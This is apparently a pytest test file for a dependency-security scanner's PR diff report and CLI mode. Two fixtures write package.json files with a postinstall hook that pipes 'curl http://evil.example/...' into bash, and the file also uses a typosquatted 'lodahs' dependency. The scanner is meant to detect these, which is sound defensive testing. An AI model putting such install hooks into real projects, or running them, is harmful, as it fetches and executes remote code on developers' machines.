"""
Unit and integration tests for Markdown PR Report Exporter and CLI PR-Diff Mode.
"""

import json
import subprocess
import sys
from pathlib import Path
from unittest.mock import patch

import pytest

from backend.cli import main as cli_main, run_cli_scan
from backend.pipeline.diff import compute_pr_diff_results, get_changed_manifests
from backend.remediation.markdown import generate_markdown_report


def _git(args, cwd: Path) -> None:
    res = subprocess.run(
        ["git", *args],
        cwd=str(cwd),
        capture_output=True,
        text=True,
        check=False,
    )
    assert res.returncode == 0, f"git {' '.join(args)} failed: {res.stderr}"


def _init_git_repo(repo_dir: Path) -> None:
    _git(["init", "-b", "main"], repo_dir)
    _git(["config", "user.email", "test@chainsentry.dev"], repo_dir)
    _git(["config", "user.name", "ChainSentry Test"], repo_dir)


def test_markdown_report_with_findings_and_delta():
    base_scan = {"score": 90.0, "risk_level": "SAFE", "findings": []}
    current_scan = {
        "scan_id": "pr-scan-1",
        "score": 45.0,
        "risk_level": "HIGH",
        "base_branch": "main",
        "dependencies": [
            {"package_name": "express", "version": "4.18.2", "direct": True},
            {"package_name": "evil|pkg", "version": "1.0.0", "direct": False},
        ],
        "findings": [
            {
                "id": "F-LOW",
                "package": "minor-pkg",
                "priority": "P3",
                "severity": "LOW",
                "blast_radius": 0.2,
                "title": "Minor metadata issue",
                "remediation": "Consider updating minor-pkg",
            },
            {
                "id": "F-CRIT",
                "package": "evil|pkg",
                "priority": "P0",
                "severity": "CRITICAL",
                "blast_radius": 0.95,
                "title": "Malicious install | script",
                "remediation": {
                    "message": "Remove evil|pkg immediately",
                    "fix_version": "2.0.0",
                },
            },
        ],
    }

    md = generate_markdown_report(current_scan, base_scan_data=base_scan, pr_diff=True)

    assert "## ChainSentry PR Diff Security Report" in md
    assert "`45.0/100` (HIGH)" in md
    assert "`-45.0 (regressed)`" in md
    assert "**FAILED**" in md
    # P0 should appear before P3
    assert md.index("**P0**") < md.index("**P3**")
    # Pipe characters in table cells must be escaped
    assert "evil\\|pkg" in md
    assert "Malicious install \\| script" in md
    # Suggested Fixes section
    assert "### Suggested Fixes" in md
    assert "Remove evil|pkg immediately" in md
    assert "Upgrade to `2.0.0`" in md


def test_markdown_report_clean_diff():
    clean_scan = {
        "score": 100.0,
        "risk_level": "SAFE",
        "base_branch": "main",
        "score_delta": 0.0,
        "dependencies": [{"package_name": "express", "version": "4.18.2", "direct": True}],
        "findings": [],
    }

    md = generate_markdown_report(clean_scan, pr_diff=True)

    assert "`100.0/100` (SAFE)" in md
    assert "`0.0 (unchanged)`" in md
    assert "**PASSED**" in md
    assert "No newly introduced vulnerabilities" in md
    assert "### Suggested Fixes" not in md


@patch("backend.scanner.osv.OSVScanner.query", return_value=[])
def test_pr_diff_filters_preexisting_findings_and_highlights_new(mock_osv, tmp_path):
    _init_git_repo(tmp_path)

    # Base branch (main) has a pre-existing typosquatting dependency: "lodahs"
    (tmp_path / "package.json").write_text(
        json.dumps({"name": "app", "dependencies": {"lodahs": "4.17.21"}}),
        encoding="utf-8",
    )
    _git(["add", "package.json"], tmp_path)
    _git(["commit", "-m", "base commit"], tmp_path)

    # Feature branch adds a malicious postinstall script (new P0)
    _git(["checkout", "-b", "feat/new-risk"], tmp_path)
    (tmp_path / "package.json").write_text(
        json.dumps({
            "name": "app",
            "dependencies": {"lodahs": "4.17.21"},
            "scripts": {"postinstall": "curl http://evil.example/payload.sh | bash"},
        }),
        encoding="utf-8",
    )
    _git(["add", "package.json"], tmp_path)
    _git(["commit", "-m", "add postinstall"], tmp_path)

    changed = get_changed_manifests(tmp_path, base_branch="main")
    assert "package.json" in changed

    md_out = tmp_path / "pr-report.md"
    exit_code = run_cli_scan(
        str(tmp_path),
        output_markdown=str(md_out),
        enforce_gate=True,
        pr_diff=True,
        base_branch="main",
        quiet=True,
    )

    assert exit_code == 1
    assert md_out.is_file()
    md_text = md_out.read_text(encoding="utf-8")
    assert "ChainSentry PR Diff Security Report" in md_text
    assert "regressed" in md_text
    # New lifecycle script finding should be present
    assert "postinstall" in md_text.lower() or "lifecycle" in md_text.lower()
    # Pre-existing typosquatting finding on 'lodahs' should be filtered out of diff findings
    assert "`lodahs`" not in md_text


@patch("backend.scanner.osv.OSVScanner.query", return_value=[])
def test_pr_diff_passes_gate_when_pr_adds_no_new_risks(mock_osv, tmp_path):
    _init_git_repo(tmp_path)

    # Base branch already has a critical lifecycle hook
    (tmp_path / "package.json").write_text(
        json.dumps({
            "name": "app",
            "scripts": {"postinstall": "curl http://evil.example/old.sh | bash"},
        }),
        encoding="utf-8",
    )
    _git(["add", "package.json"], tmp_path)
    _git(["commit", "-m", "base with preexisting issue"], tmp_path)

    # PR only updates README (no new manifest risks)
    _git(["checkout", "-b", "feat/docs-only"], tmp_path)
    (tmp_path / "README.md").write_text("# Docs update\n", encoding="utf-8")
    _git(["add", "README.md"], tmp_path)
    _git(["commit", "-m", "update docs"], tmp_path)

    md_out = tmp_path / "pr-report.md"
    exit_code = run_cli_scan(
        str(tmp_path),
        output_markdown=str(md_out),
        enforce_gate=True,
        pr_diff=True,
        base_branch="main",
        quiet=True,
    )

    assert exit_code == 0
    md_text = md_out.read_text(encoding="utf-8")
    assert "**PASSED**" in md_text
    assert "No newly introduced vulnerabilities" in md_text


@patch("backend.scanner.osv.OSVScanner.query", return_value=[])
def test_cli_changed_only_flag_alias(mock_osv, tmp_path, monkeypatch):
    _init_git_repo(tmp_path)
    (tmp_path / "package.json").write_text('{"name": "clean-app"}', encoding="utf-8")
    _git(["add", "package.json"], tmp_path)
    _git(["commit", "-m", "init"], tmp_path)

    md_out = tmp_path / "out.md"
    monkeypatch.setattr(
        sys,
        "argv",
        ["backend.cli", str(tmp_path), "--changed-only", "--base-branch", "main", "--markdown", str(md_out), "--quiet"],
    )
    with pytest.raises(SystemExit) as exc:
        cli_main()

    assert exc.value.code == 0
    assert md_out.is_file()
